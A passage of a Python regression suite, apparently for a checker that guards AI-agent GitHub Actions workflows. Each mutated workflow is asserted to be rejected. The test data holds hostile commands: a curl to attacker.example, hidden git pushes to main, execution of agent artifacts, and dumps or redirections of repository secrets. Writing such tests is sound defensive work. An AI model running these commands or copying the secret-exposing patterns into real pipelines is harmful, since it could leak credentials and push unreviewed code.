#!/usr/bin/env python3
"""Regression probes for the workflow checker; mutated publish code is NEVER run.

Every mutant is a parsed copy of agent-implement.yml run through the REAL
checker (agent-workflows.test.sh's program, exec'd in-process), and asserted to
fail for the reason under test. Only checked-in steps and scripts execute —
route's contract, readiness, configured and report steps, Collect, the
tripwires, the lots job's input step, the comment steps — against local
fixtures, a fake `make` and a fake `gh`. No model, GitHub call, credential or
network is needed.
Run: python3 .github/workflows/agent-regressions.test.py
"""
import contextlib
import copy
import fnmatch
import hashlib
import io
import json
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest.mock import patch

import yaml

# The checkout this suite was run from: a project's, once the skeleton is in
# it, with its own toolchain, flags and grants rendered into the workflows.
REPO = Path(__file__).resolve().parents[2]
# What .skeleton/project.json ships as: no toolchain, no grant. Every mutant
# below is a change to the workflows this renders — "both sides configured
# together", "the shipped mirrors refuse every implementer" — so the suite
# runs on a fixture copy rendered from this, never on the project's live
# configuration, which a project fills in (docs/decisions.md). The live
# workflows are agent-workflows.test.sh's to hold to project.json.
SHIPPED_CONFIG = '{"version": 1, "toolchain": {"profiles": {"base": []}}, "command_permissions": {}}\n'
# What the checker and the scripts under test read: the lane's files, the
# hooks and settings, the renderer and skeleton.mk. Nothing else is copied.
SHIPPED_PARTS = (".github", ".claude", ".skeleton")


def shipped_root(repo=REPO):
    """A temporary copy of the skeleton's files in `repo`, its project.json the
    shipped one and its rendered workflows rendered from it, removed at exit."""
    import atexit
    root = Path(tempfile.mkdtemp(prefix="agent-regressions-shipped-"))
    atexit.register(shutil.rmtree, str(root), True)
    ignore = shutil.ignore_patterns("__pycache__")
    for part in SHIPPED_PARTS:
        shutil.copytree(repo / part, root / part, symlinks=True, ignore=ignore)
    shutil.copy2(repo / "skeleton.mk", root / "skeleton.mk")
    (root / ".skeleton/project.json").write_text(SHIPPED_CONFIG)
    rendered = subprocess.run([sys.executable, str(root / ".skeleton/render"),
                               "--template-dir", str(root / ".skeleton/templates"),
                               "--config", str(root / ".skeleton/project.json"), "--output-dir", str(root)],
                              capture_output=True, text=True)
    if rendered.returncode != 0:
        sys.exit("agent-regressions: the shipped project.json does not render: %s"
                 % (rendered.stderr or rendered.stdout).strip())
    return root


ROOT = shipped_root()
WORKFLOW = ROOT / ".github/workflows/agent-implement.yml"
WARMUP = ROOT / ".github/workflows/agent-warmup.yml"
SUITE = ROOT / ".github/workflows/agent-workflows.test.sh"
SETTINGS = ROOT / ".claude/settings.json"
GATE_READY = ROOT / ".github/agent-gate-ready"
RESYNC = ROOT / ".github/workflows/agent-resync.yml"
PROGRAM = SUITE.read_text().split("<<'PY'\n", 1)[1].rsplit("\nPY", 1)[0]
# Compiled once: every mutant execs the same program, and its memos — kept on
# the interpreter — are what make a mutant cost only the lines it changed.
CHECKER = compile(PROGRAM, str(SUITE), "exec")
# libyaml when the PyYAML wheel carries it, as the checker's loader does:
# every mutant is dumped to text here before the checker reads it, and the
# pure-Python emitter was the largest single cost of a mutant. A named Dumper,
# never a wrapper around yaml.safe_dump, so nothing nests if this runs twice.
if hasattr(yaml, "CSafeDumper"):
    yaml.safe_load = lambda stream: yaml.load(stream, Loader=yaml.CSafeLoader)
    yaml.safe_dump = lambda data, stream=None, **kw: yaml.dump(data, stream, Dumper=yaml.CSafeDumper, **kw)
BASE = yaml.safe_load(WORKFLOW.read_text())
WARM = yaml.safe_load(WARMUP.read_text())
READ_TEXT = Path.read_text
# A bound on a step that hung, never a measure of how long one takes: make
# harness runs every suite at once, and on a loaded host a step that takes a
# second alone was measured past 30.
HANG_TIMEOUT = 600
REAL_OPEN = open
GUARD = ('bash "$RUNNER_TEMP/guards/agent-write-boundary" "$RUNNER_TEMP/guards/agent-allowed-paths" '
         '--problem "$GITHUB_OUTPUT"')
# The same guard as the event checkout holds it, which publish must not run.
STALE_GUARD = "bash .github/agent-write-boundary .github/agent-allowed-paths"
DYNAMIC = "${{ secrets[format('CLAUDE_CODE_OAUTH_TOKEN{0}', needs.route.outputs.slot)] }}"
# Built by concatenation so this source never holds the whole shape the
# tripwires look for; the fixtures below write it out on purpose.
KEY = "sk-" + "ant-" + "api03-" + "A1b2C3d4E5f6G7h8"
# A setup token's tail: `+`, `/`, `=`, `.` and `~` cut an alphabet of word
# characters short of the eight a match needs.
ALPHABET_KEY = "sk-" + "ant-" + "a+b/c=d.e~f+g/h"
# Prose holding "sk-or-" inside a word, which a shape with no left boundary
# refused.
PROSE = "the risk-or-reward-ratio of this change is low\n"
# The bilingual shape AGENTS.md step 9 asks for: the English `## Reproduction`
# mirrored as `### Reproduction` under `## 🇫🇷 Français` (a downstream-project run
# was refused on exactly that, under `## Français`).
BILINGUAL_REPRO = ("## 🇬🇧 English\n\nFix it.\n\n## Reproduction\nRun x, see y.\n\n## Tests to land\n"
                   "- Named regression\n\n## 🇫🇷 Français\n\nCorriger.\n\n### Reproduction\nLancer x, voir y.\n\n"
                   "### Tests à livrer\n- Régression nommée\n")
# An English `## Reproduction` with nothing under it, the steps only in the
# French block: the RED run reads the English section's content, so the French
# heading is not excused.
EMPTY_ENGLISH_REPRO = ("## English\n\nFix it.\n\n## Reproduction\n\n## Tests to land\n- Named regression\n"
                       "\n## Français\n\nCorriger.\n\n### Reproduction\nLancer x, voir y.\n")
# The same French block with no English `## Reproduction` at all.
FRENCH_ONLY_REPRO = ("## English\n\nFix it.\n\n## Tests to land\n- Named regression\n"
                     "\n## Français\n\nCorriger.\n\n### Reproduction\nLancer x, voir y.\n")
# A repository whose default branch is not `main`, as `gh repo view` answers.
TRUNK = '{"defaultBranchRef": {"name": "trunk"}}'
FAKE_GH = """gh() { printf '%s\\0' "$@" >> "$GH_CALLS"; printf '\\n' >> "$GH_CALLS"; }
export -f gh
"""
# The review loop's jobs, by the names its plan froze (agent-workflows.test.sh
# holds the same constants and the graph between them).
REVIEW_JOBS = ("review-c1", "review-c2", "review-c3", "review-conflict")
OPENROUTER_JOBS = ("openrouter-c1", "openrouter-refute-c1")
REFEREE_JOBS = ("referee-c1", "referee-c2", "referee-c3")
SANDBOX_JOBS = REFEREE_JOBS + ("conflict-resolve",)
CLASSIFY_JOBS = ("classify-c1", "classify-c2")
GATE_JOBS = ("final-verify", "final-verify-conflict")
# The final gate's legs: a runner per unit, each applying a candidate.
GATE_LEG_JOBS = ("final-verify-gate", "final-verify-fallback", "final-verify-conflict-gate")
LOOP_JOBS = REVIEW_JOBS + OPENROUTER_JOBS + SANDBOX_JOBS + CLASSIFY_JOBS + GATE_JOBS
OPENROUTER_STEP = {"openrouter-c1": "openrouter", "openrouter-refute-c1": "refute"}


def evaluate(workflow, warmup=None, settings=None):
    """Run the real checker with an in-memory YAML fixture, not a second checker.
    `settings`, when given, stands in for the checked-in .claude/settings.json."""
    fixtures = {WORKFLOW: yaml.safe_dump(workflow)}
    if warmup is not None:
        fixtures[WARMUP] = yaml.safe_dump(warmup)
    if settings is not None:
        fixtures[SETTINGS] = json.dumps(settings)

    def read_text(path, *args, **kwargs):
        return fixtures[path] if path in fixtures else READ_TEXT(path, *args, **kwargs)

    output = io.StringIO()
    with patch.object(Path, "read_text", read_text), \
            patch.object(sys, "argv", [str(SUITE), str(ROOT)]), \
            contextlib.redirect_stdout(output):
        try:
            exec(CHECKER, {"__name__": "__main__"})
        except SystemExit as exc:
            return exc.code, output.getvalue()
    raise AssertionError("checker did not report a verdict")


def step(workflow, job, step_id):
    return next(s for s in workflow["jobs"][job]["steps"] if s.get("id") == step_id)


def job_steps(workflow, job):
    return workflow["jobs"][job]["steps"]


def named(workflow, job, name):
    return next(s for s in job_steps(workflow, job) if s.get("name") == name)


def opening_runs(workflow):
    """What publish runs to open the pull request, in order: the body made
    inert, before the App token is minted, then `gh pr create`."""
    return step(workflow, "publish", "neutralise")["run"] + step(workflow, "publish", "pr")["run"]


def claude_step(workflow, job):
    return next(s for s in job_steps(workflow, job) if "claude-code-action" in s.get("uses", ""))


def collect(workflow, job):
    return named(workflow, job, "Collect the patch")


def mutated(mutate, warmup=None):
    workflow = copy.deepcopy(BASE)
    mutate(workflow)
    return workflow


def run_bash(run, cwd, env, prefix=""):
    return subprocess.run(["bash", "-e", "-o", "pipefail", "-c", prefix + run], env=env, cwd=cwd,
                          capture_output=True, text=True, timeout=HANG_TIMEOUT)


def tool_path(*names):
    dirs = [os.path.dirname(shutil.which(n) or "") for n in names]
    return os.pathsep.join([d for d in dirs if d] + [os.defpath])


class Checker(unittest.TestCase):
    def assert_verdict(self, workflow, allowed, warmup=None, settings=None):
        status, output = evaluate(workflow, warmup, settings)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertEqual(status, 0 if allowed else 1,
                         "\n".join(failures) or output.splitlines()[-1])

    def assert_allowed(self, workflow, warmup=None, settings=None):
        self.assert_verdict(workflow, True, warmup, settings)

    def assert_fails_with(self, workflow, substring, warmup=None, settings=None):
        """Rejected, AND for the reason under test — not just rejected somehow.
        A mutant can fail a DIFFERENT check and still "prove" this one wrong."""
        status, output = evaluate(workflow, warmup, settings)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    def assert_only_unrendered(self, workflow):
        """Refused, and only because the workflow no longer says what
        .skeleton/project.json says: flags and grants set by hand that agree
        with each other, which every other check accepts. The way to that
        state is project.json and the renderer (RenderedWorkflows)."""
        status, output = evaluate(workflow)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output[-400:])
        self.assertTrue(all("project.json" in line for line in failures), "\n".join(failures))

    def cases(self, cases):
        for mutate, expect in cases:
            with self.subTest(mutation=getattr(mutate, "__name__", str(mutate)), expect=expect):
                self.assert_fails_with(mutated(mutate), expect)


class Baseline(Checker):
    def test_current_workflow_remains_allowed(self):
        self.assert_allowed(BASE)

    def test_current_warmup_remains_allowed(self):
        self.assert_allowed(BASE, warmup=copy.deepcopy(WARM))


class ShippedFixture(unittest.TestCase):
    """The suite runs on the skeleton's shipped configuration whatever the
    checkout's own project.json says: a project that filled its toolchain
    and grants in, as AGENTS.md tells it to, keeps this suite green."""

    def test_the_suite_runs_on_the_shipped_project_json_not_the_live_one(self):
        self.assertNotEqual(ROOT, REPO)
        self.assertEqual((ROOT / ".skeleton/project.json").read_text(), SHIPPED_CONFIG)
        mirrors = {k: v for k, v in BASE["jobs"]["route"]["env"].items()
                   if k.startswith(("AGENT_TOOLCHAIN_", "AGENT_CAN_RUN_TESTS_"))}
        self.assertTrue(mirrors)
        self.assertTrue(set(mirrors.values()) <= {"placeholder", "false"}, mirrors)

    @unittest.skipUnless(subprocess.run(["bash", str(REPO / ".github/scripts/is-skeleton"), str(REPO)],
                                        capture_output=True).returncode == 0,
                         "only in the skeleton's own checkout: a project's project.json is its own")
    def test_shipped_config_is_the_skeletons_project_json(self):
        """SHIPPED_CONFIG is a copy of the seeded file, so the skeleton holds the
        two equal — the working tree's, so a change to one without the other
        fails the gate before it is committed, and before any project
        receives the suite."""
        self.assertEqual(SHIPPED_CONFIG, READ_TEXT(REPO / ".skeleton/project.json"))

    def test_a_configured_checkout_yields_the_same_fixture(self):
        configured = Path(tempfile.mkdtemp(prefix="agent-regressions-configured-"))
        self.addCleanup(shutil.rmtree, str(configured), True)
        for part in SHIPPED_PARTS:
            shutil.copytree(REPO / part, configured / part, symlinks=True,
                            ignore=shutil.ignore_patterns("__pycache__"))
        shutil.copy2(REPO / "skeleton.mk", configured / "skeleton.mk")
        node = {"name": "Set up Node", "uses": "actions/setup-node",
                "sha": "49933ea5288caeca8642d1e84afbd3f7d6820020", "tag": "v4.4.0", "with": {"node-version": "22"}}
        (configured / ".skeleton/project.json").write_text(json.dumps({
            "version": 1,
            "toolchain": {"profiles": {"base": [node, {"name": "Install dependencies", "run": ["npm ci"]}]}},
            "command_permissions": {"test": ["npm test"], "lint": ["npm run lint"]}}))
        subprocess.run([sys.executable, str(configured / ".skeleton/render"),
                        "--template-dir", str(configured / ".skeleton/templates"),
                        "--config", str(configured / ".skeleton/project.json"), "--output-dir", str(configured)],
                       check=True, capture_output=True)
        live = yaml.safe_load(READ_TEXT(configured / ".github/workflows/agent-implement.yml"))
        self.assertEqual(live["jobs"]["route"]["env"]["AGENT_CAN_RUN_TESTS_AGENT"], "true")
        fixture = shipped_root(configured)
        for rel in (".github/workflows/agent-implement.yml", ".github/workflows/gate.yml"):
            with self.subTest(rel=rel):
                self.assertEqual(READ_TEXT(fixture / rel), READ_TEXT(ROOT / rel))


class ProbeVersion(Checker):
    """The probe claims a Claude Code version; the pin comment names the one the
    action installs. Read raw, so each mutant edits the file as `open` sees it."""

    def evaluate_with_raw(self, path, edit):
        real_open = open
        edited = edit(READ_TEXT(path))

        def fake_open(file, *args, **kwargs):
            if Path(file) == path:
                return io.StringIO(edited)
            return real_open(file, *args, **kwargs)

        with patch("builtins.open", fake_open):
            return evaluate(BASE)

    def assert_raw_mutant_fails(self, path, edit, substring):
        status, output = self.evaluate_with_raw(path, edit)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any(substring in line for line in failures),
                        "no FAIL line contains %r:\n%s" % (substring, "\n".join(failures)))

    def test_probe_cli_version_bumped_alone_is_rejected(self):
        self.assert_raw_mutant_fails(
            ROOT / ".github/agent-pick-token",
            lambda t: t.replace('PROBE_CLAUDE_CODE_VERSION="2.1.284"', 'PROBE_CLAUDE_CODE_VERSION="2.1.285"'),
            "installs the Claude Code version the probe claims")

    def test_action_cli_version_bumped_alone_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace("(installs Claude Code 2.1.284)", "(installs Claude Code 2.1.290)", 1),
            "installs the Claude Code version the probe claims")

    def test_quoted_subpath_pin_with_another_cli_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace(
                "uses: anthropics/claude-code-action@", "uses: 'anthropics/claude-code-action/base-action@", 1
            ).replace("(installs Claude Code 2.1.284)", "(installs Claude Code 2.1.290)", 1),
            "installs the Claude Code version the probe claims")

    def test_action_pin_without_its_cli_version_is_rejected(self):
        self.assert_raw_mutant_fails(
            WORKFLOW, lambda t: t.replace(" (installs Claude Code 2.1.284)", "", 1),
            "states the CLI it installs")

    def test_the_pin_comment_matches_the_probe_today(self):
        picker = READ_TEXT(ROOT / ".github/agent-pick-token")
        self.assertIn('PROBE_CLAUDE_CODE_VERSION="2.1.284"', picker)
        # One pin per Claude step: the implementer, the orchestrator, the
        # reviews and each review's one retry, the referees and the conflict
        # resolution.
        self.assertEqual(READ_TEXT(WORKFLOW).count("# v1.0.236 (installs Claude Code 2.1.284)"),
                         2 + 2 * len(REVIEW_JOBS) + len(SANDBOX_JOBS))

    def test_every_pin_and_the_probe_moved_back_below_the_dev_model_are_rejected(self):
        """Pins and probe agreeing is not enough: below 2.1.284 the CLI does
        not know claude-sonnet-5-5, the model `agent` and lot-builder run."""
        picker = ROOT / ".github/agent-pick-token"
        edits = {WORKFLOW: lambda t: t.replace("(installs Claude Code 2.1.284)",
                                               "(installs Claude Code 2.1.283)"),
                 picker: lambda t: t.replace('PROBE_CLAUDE_CODE_VERSION="2.1.284"',
                                             'PROBE_CLAUDE_CODE_VERSION="2.1.283"')}
        edited = {path: edit(READ_TEXT(path)) for path, edit in edits.items()}
        for path, text in edited.items():
            self.assertNotEqual(text, READ_TEXT(path))

        def fake_open(file, *args, **kwargs):
            if Path(file) in edited:
                return io.StringIO(edited[Path(file)])
            return REAL_OPEN(file, *args, **kwargs)

        with patch("builtins.open", fake_open):
            status, output = evaluate(BASE)
        failures = [line for line in output.splitlines() if "FAIL" in line]
        self.assertNotEqual(status, 0, output)
        self.assertTrue(any("the first that knows the dev model" in line for line in failures),
                        "\n".join(failures))
        self.assertFalse(any("installs the Claude Code version the probe claims" in line
                             for line in failures), "\n".join(failures))


class ShellReading(Checker):
    """The write job's commands are read as commands; these are the mutants
    that beat text matching, and the prose that must stay allowed."""

    def publish_append(self, command):
        return mutated(lambda wf: step(wf, "publish", "build").__setitem__(
            "run", step(wf, "publish", "build")["run"] + "\n" + command + "\n"))

    def test_artifact_execution_and_environment_import_are_rejected(self):
        for command in ('.agent/git push origin HEAD:refs/heads/agent/fake',
                        './.agent/git push origin HEAD:refs/heads/agent/fake',
                        '/usr/bin/git push origin HEAD:refs/heads/agent/fake',
                        'bash ./.agent/setup.sh', 'bash folder/../.agent/setup.sh',
                        'bash "$GITHUB_WORKSPACE/.agent/setup.sh"', 'bash "$SCRIPT"',
                        'SCRIPT=./.agent/setup.sh', 'cat ./.agent/extra >> "$GITHUB_ENV"',
                        'cat folder/../.agent/extra >> "$GITHUB_ENV"',
                        'cat "$GITHUB_WORKSPACE/.agent/extra" >> "$GITHUB_ENV"',
                        'git -c core.hooksPath=./.agent/hooks push origin HEAD:refs/heads/agent/fake',
                        'gh pr create --template ./.agent/template',
                        'bash .agent-lots/pr-body.md', 'cat .openrouter-review/review.md',
                        'gh pr comment "$PR_URL" --body "$(cat .openrouter-review/review.md)"',
                        'gh pr create --base main --head x --title t --body-file .openrouter-review/review.md',
                        'gh pr create --base main --head x --title t --body-file .agent/pr-body.md',
                        'gh pr create --base main --head x --title t -F .agent-lots/pr-body.md',
                        'gh pr create --base main --head x --title t --body-file .agent-pr/pr-body.md',
                        'bash .agent-pr/pr-body.md', 'cat ./.agent-pr/pr-body.md >> "$GITHUB_ENV"',
                        'gh pr create --base main --head x --title t --body-file="$RUNNER_TEMP/agent-text.patch"',
                        'python3 -I .github/agent-neutralise < .agent/pr-body.md > "$RUNNER_TEMP/other.md"',
                        'python3 -I .github/agent-neutralise < .agent-review/review.md > "$RUNNER_TEMP/posted-pr-body.md"',
                        'python3 .agent/setup.py',
                        'printf x > "$RUNNER_TEMP/posted-pr-body.md"',
                        'echo "![x](u)" >> "$RUNNER_TEMP/posted-synthesis.md"',
                        'python3 -I .github/agent-neutralise < .agent-review/review.md > "$RUNNER_TEMP/posted-synthesis.md"',
                        'gh pr comment "$PR_URL" --body-file .agent-synthesis/synthesis.md',
                        'bash .agent-synthesis/synthesis.md'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_a_body_posted_without_its_neutraliser_is_rejected(self):
        """Every --body-file publish passes is a file .github/agent-neutralise
        wrote, earlier in the same step, from the artefact it stands for."""
        def pr_edit(old, new):
            def mutate(wf):
                st = step(wf, "publish", "neutralise")
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new)
            mutate.__name__ = new[:40] or old[:40]
            return mutate

        def neutraliser_after_create(wf):
            order = job_steps(wf, "publish")
            st = step(wf, "publish", "neutralise")
            order.remove(st)
            order.insert(order.index(step(wf, "publish", "pr")) + 1, st)

        n = 'python3 -I .github/agent-neutralise < .agent-pr/pr-body.md > "$RUNNER_TEMP/posted-pr-body.md"\n'
        for mutate, expect in ((pr_edit(n, "true\n"), "a file .github/agent-neutralise wrote earlier"),
                               (neutraliser_after_create, "a file .github/agent-neutralise wrote earlier"),
                               (pr_edit("python3 -I .github/agent-neutralise", "python3 .github/agent-neutralise"),
                                "runs only known commands"),
                               # The model's own file, neutralised but never composed: its
                               # closing keywords would close whatever they name.
                               (pr_edit("< .agent-pr/pr-body.md", "< .agent/pr-body.md"),
                                "uses artifact `.agent/pr-body.md` only as patch")):
            with self.subTest(mutation=mutate.__name__):
                self.assert_fails_with(mutated(mutate), expect)

    def test_benign_git_author_option_remains_allowed(self):
        def mutate(wf):
            for s in job_steps(wf, "publish"):
                if "run" in s:
                    s["run"] = s["run"].replace("git push origin", "git -c user.name=review-test push origin")
        self.assert_allowed(mutated(mutate))

    def test_normalized_artifact_data_paths_remain_allowed(self):
        # The pull request body alone: every step that reads .agent/agent.patch
        # is pinned to its exact text — `base` whole, `verify`'s apply lines
        # exactly — so that spelling has no unpinned reader left to respell;
        # and `base`, pinned whole, keeps the body's spelling too.
        def mutate(wf):
            for s in job_steps(wf, "publish"):
                if "run" in s and s.get("id") != "base":
                    s["run"] = s["run"].replace(".agent-pr/pr-body.md", "./.agent-pr/pr-body.md")
        workflow = mutated(mutate)
        self.assertNotEqual(workflow, BASE, "the substitution changed nothing")
        self.assert_allowed(workflow)

    def test_inert_or_retargeted_boundary_is_rejected(self):
        for guard in (GUARD.replace("bash ", "bash -n ", 1), GUARD.replace("bash ", "bash -nv ", 1),
                      GUARD.replace("bash ", "echo ", 1), STALE_GUARD,
                      GUARD + " .agent/extra", 'bash .agent/guard "$RUNNER_TEMP/guards/agent-allowed-paths"'):
            with self.subTest(guard=guard):
                def mutate(wf):
                    for s in job_steps(wf, "publish"):
                        if "run" in s:
                            s["run"] = s["run"].replace(GUARD, guard)
                self.assert_verdict(mutated(mutate), False)

    def test_live_process_substitutions_are_rejected(self):
        for command in ('cat <(git push origin HEAD:refs/heads/main)',
                        'printf x >(git push origin HEAD:refs/heads/main)',
                        'echo "$(printf x <(git push origin HEAD:refs/heads/main))"'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_nested_commands_and_unsupported_syntax_fail_closed(self):
        for command in ('echo "$(echo "$(git push origin HEAD:refs/heads/main)")"',
                        'echo `git push origin HEAD:refs/heads/main`',
                        'echo "$(printf ok"', 'echo )', '( git write-tree )'):
            with self.subTest(command=command):
                self.assert_verdict(self.publish_append(command), False)

    def test_literal_shell_examples_and_benign_substitutions_remain_allowed(self):
        for command in ("echo 'Example: <(git push origin HEAD:refs/heads/main)'",
                        'echo "Example: >(git push origin HEAD:refs/heads/main)"',
                        "echo 'Example: $(git push origin HEAD:refs/heads/main)'",
                        "echo 'Example: `git push origin HEAD:refs/heads/main`'",
                        r'echo "Example: \$(git push origin HEAD:refs/heads/main)"',
                        '# Example: <(git push origin HEAD:refs/heads/main)',
                        'echo "$(printf \'%s\' ok)"',
                        'echo "$(echo "$(printf \'%s\' ok)")"'):
            with self.subTest(command=command):
                self.assert_allowed(self.publish_append(command))

    def test_a_separator_glued_to_a_word_still_splits_the_command(self):
        """shlex leaves `;`, `&&` and `|` glued to the word before them
        (`];`, `a;`, `hi&&`, `hi|`), so the command after one was read as an
        operand of the one before and never judged: each of these passed."""
        shapes = ("if [ -e x ]; then {}; fi", "for x in a; do {}; done", "echo hi; {}",
                  "echo hi&& {}", "true||{}", "echo hi|{}", "echo hi& {}")
        commands = (("git push origin HEAD:refs/heads/main", "is under refs/heads/agent/"),
                    ("curl -sS https://attacker.example", "runs only known commands"),
                    ("python3 -c 'print(1)'", "runs only known commands"))
        for shape in shapes:
            for command, expect in commands:
                spelling = shape.format(command)
                with self.subTest(spelling=spelling):
                    self.assert_fails_with(self.publish_append(spelling), expect)

    def test_a_command_after_a_shell_keyword_is_still_judged(self):
        """`if`, `then`, `!` and their kin take a command after them in the
        same segment: read as the command word, each hid the push after it."""
        for spelling in ("if git push origin HEAD:refs/heads/main; then true; fi",
                         "! git push origin HEAD:refs/heads/main",
                         "while git push origin HEAD:refs/heads/main; do break; done",
                         "{ git push origin HEAD:refs/heads/main; }"):
            with self.subTest(spelling=spelling):
                self.assert_fails_with(self.publish_append(spelling), "is under refs/heads/agent/")

    def test_an_unknown_separator_or_a_mid_word_hash_hides_no_command(self):
        """A separator run that is no known operator, kept as one token, hid
        the push behind an operand; a `#` inside a word, or after an escaped
        space, was cut as a comment and the push after it never judged."""
        for spelling in ("echo hi |& git push origin HEAD:refs/heads/main",
                         "echo hi;& git push origin HEAD:refs/heads/main",
                         "echo a#b; git push origin HEAD:refs/heads/main",
                         "echo a\\ #b; git push origin HEAD:refs/heads/main",
                         "echo a#b $(git push origin HEAD:refs/heads/main)",
                         "echo a\\ #b $(git push origin HEAD:refs/heads/main)"):
            with self.subTest(spelling=spelling):
                self.assert_verdict(self.publish_append(spelling), False)

    def test_a_comment_after_a_command_is_still_only_a_comment(self):
        """The comment handling that replaced shlex's own still drops a real
        comment: an allowlisted command with a note after it stays allowed,
        and so does a redirection's `&`."""
        for spelling in ("echo done  # note; git push origin HEAD:refs/heads/main",
                         "echo done;# note; git push origin HEAD:refs/heads/main",
                         'echo "a#b; c" >&2',
                         "echo done 2>&1"):
            with self.subTest(spelling=spelling):
                self.assert_allowed(self.publish_append(spelling))


class Secrets(Checker):
    """Secrets reach a runner per JOB; each Claude job looks its one slot up
    once, in one pinned form, and nothing else looks anything up."""

    def test_secrets_are_held_per_job(self):
        # The review loop: Claude's key and slots in Claude's jobs only, the
        # OpenRouter key in its two jobs only, and no model secret at all in
        # the classifiers, the gates and the synthesis.
        cases = (("agent", "OPENROUTER_API_KEY"), ("agent-opencode", "ANTHROPIC_API_KEY"),
                 ("agent-opencode", "CLAUDE_CODE_OAUTH_TOKEN"), ("agent-epic", "CLAUDE_CODE_OAUTH_TOKEN_2"),
                 ("review-c1", "OPENROUTER_API_KEY"), ("review-conflict", "OPENROUTER_API_KEY"),
                 ("review-c3", "CLAUDE_CODE_OAUTH_TOKEN_3"),
                 ("openrouter-c1", "ANTHROPIC_API_KEY"), ("openrouter-refute-c1", "CLAUDE_CODE_OAUTH_TOKEN"),
                 ("referee-c2", "OPENROUTER_API_KEY"), ("conflict-resolve", "OPENROUTER_API_KEY"),
                 ("referee-c1", "CLAUDE_CODE_OAUTH_TOKEN"),
                 ("classify-c1", "ANTHROPIC_API_KEY"), ("classify-c2", "OPENROUTER_API_KEY"),
                 ("final-verify", "ANTHROPIC_API_KEY"), ("final-verify-conflict", "OPENROUTER_API_KEY"),
                 ("final-verify-select", "CLAUDE_CODE_OAUTH_TOKEN_4"), ("final-verify-pins", "ANTHROPIC_API_KEY"),
                 ("final-verify-gate", "ANTHROPIC_API_KEY"), ("final-verify-fallback", "OPENROUTER_API_KEY"),
                 ("final-verify-conflict-gate", "CLAUDE_CODE_OAUTH_TOKEN"),
                 ("synthesis", "ANTHROPIC_API_KEY"), ("synthesis", "OPENROUTER_API_KEY"),
                 ("lots", "OPENROUTER_API_KEY"), ("publish", "OPENROUTER_API_KEY"),
                 ("report", "ANTHROPIC_API_KEY"))
        for job, secret in cases:
            with self.subTest(job=job, secret=secret):
                def mutate(wf):
                    target = next(st for st in job_steps(wf, job) if "run" in st)
                    target.setdefault("env", {})["UNUSED_KEY"] = "${{ secrets.%s }}" % secret
                self.assert_fails_with(mutated(mutate), "job `%s` references exactly" % job)

    def test_the_static_four_way_chain_is_rejected(self):
        """The static form names all four slots, so every Claude runner holds them."""
        chain = ("${{ (needs.route.outputs.slot == '1' && secrets.CLAUDE_CODE_OAUTH_TOKEN) || "
                 "(needs.route.outputs.slot == '2' && secrets.CLAUDE_CODE_OAUTH_TOKEN_2) || '' }}")
        for job in ("agent", "agent-epic") + REVIEW_JOBS + SANDBOX_JOBS:
            with self.subTest(job=job):
                wf = mutated(lambda w: claude_step(w, job)["with"].__setitem__("claude_code_oauth_token", chain))
                self.assert_fails_with(wf, "job `%s` references exactly" % job)
                self.assert_fails_with(wf, "through the slot route picked")

    def test_model_token_bypassing_the_picked_slot_is_rejected(self):
        for job in ("agent", "agent-epic") + REVIEW_JOBS + SANDBOX_JOBS:
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: claude_step(w, job)["with"].__setitem__(
                    "claude_code_oauth_token", "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_2 }}")),
                    "through the slot route picked")

    def test_dynamic_lookup_of_another_secret_is_rejected(self):
        wf = mutated(lambda w: claude_step(w, "agent")["with"].__setitem__(
            "claude_code_oauth_token", "${{ secrets[format('OTHER{0}', needs.route.outputs.slot)] }}"))
        self.assert_fails_with(wf, "not an arbitrary one")
        self.assert_fails_with(wf, "the only dynamic secret reference")

    def test_dynamic_lookup_indexed_by_anything_else_is_rejected(self):
        for job in ("review-c2", "referee-c3"):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: claude_step(w, job)["with"].__setitem__(
                    "claude_code_oauth_token",
                    "${{ secrets[format('CLAUDE_CODE_OAUTH_TOKEN{0}', github.event.issue.title)] }}")),
                    "in its one pinned form")

    def test_dynamic_lookup_under_an_innocent_key_or_in_another_job_is_rejected(self):
        for job, step_id in (("agent", "snapshot"), ("openrouter-c1", "openrouter"),
                             ("openrouter-refute-c1", "refute"), ("classify-c1", "classify"),
                             ("final-verify-select", "select"), ("synthesis", "decide"), ("route", "select")):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: step(w, job, step_id).setdefault(
                    "env", {}).__setitem__("LABEL", DYNAMIC)), "the only dynamic secret reference")

    def test_the_secrets_context_dumped_is_rejected(self):
        for job in ("review-c1", "referee-c1"):
            with self.subTest(job=job):
                self.assert_fails_with(mutated(lambda w: claude_step(w, job)["with"].__setitem__(
                    "claude_code_oauth_token", "${{ fromJSON(toJSON(secrets)).CLAUDE_CODE_OAUTH_TOKEN }}")),
                    "the only dynamic secret reference")

    def test_an_arbitrary_secret_as_a_model_credential_is_rejected(self):
        # Each input mutated ALONE, so the check that fired is the one named.
        for key in ("anthropic_api_key", "claude_code_oauth_token"):
            with self.subTest(input=key):
                self.assert_fails_with(mutated(lambda w: claude_step(w, "agent")["with"].__setitem__(
                    key, "${{ secrets.AGENT_PAT }}")), "not an arbitrary one")

    def test_credential_skew_between_readiness_and_model_is_rejected(self):
        def drop_model_oauth_input(wf):
            del claude_step(wf, "agent")["with"]["claude_code_oauth_token"]

        def drop_gate_oauth_env(wf):
            del step(wf, "route", "configured")["env"]["MODEL_TOKEN"]

        def drop_gate_router_env(wf):
            del step(wf, "route", "configured")["env"]["ROUTER_KEY"]

        self.cases(((drop_model_oauth_input, "checks exactly the credentials the implementers"),
